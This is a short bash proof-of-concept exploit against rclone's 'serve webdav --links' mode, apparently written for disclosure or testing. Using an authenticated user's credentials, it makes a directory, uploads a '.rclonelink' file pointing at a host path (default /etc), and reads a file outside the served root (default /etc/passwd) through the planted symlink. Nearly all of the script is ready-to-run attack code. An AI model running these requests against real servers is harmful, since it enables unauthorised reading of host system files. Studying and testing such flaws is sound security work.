#!/bin/bash
# rclone 1.76.0, "serve webdav --links": a logged-in user plants a symlink and reads a
# directory outside the served root.
#
# Usage: BASE=http://127.0.0.1:8095 ME=alice ME_PW=alicepw TARGET=/etc FILE=passwd ./poc-webdav.sh
# Needs: bash, curl. Run it only against a server you own. It creates one symlink in the served root.
set -u
BASE=${BASE:-http://127.0.0.1:8095}; ME=${ME:-alice}; ME_PW=${ME_PW:-alicepw}; TARGET=${TARGET:-/etc}; FILE=${FILE:-passwd}
N=poc$$
req() { echo; echo "> $*"; curl -s -w '\n[HTTP %{http_code}]\n' -u "$ME:$ME_PW" "$@"; }

echo "== 1. Create an empty directory /$N (expect 201)"
req -X MKCOL "$BASE/$N"

echo; echo "== 2. Upload /$N.rclonelink with body $TARGET (expect 201). rclone replaces the directory with a symlink."
req -X PUT --data-binary "$TARGET" "$BASE/$N.rclonelink"

echo; echo "== 3. Read $TARGET/$FILE of the server host through /$N/ (expect 200; first line shown)"
echo; echo "> GET $BASE/$N/$FILE"
curl -s -u "$ME:$ME_PW" "$BASE/$N/$FILE" | head -n 1
curl -s -o /dev/null -w '[HTTP %{http_code}, %{size_download} bytes]\n' -u "$ME:$ME_PW" "$BASE/$N/$FILE"
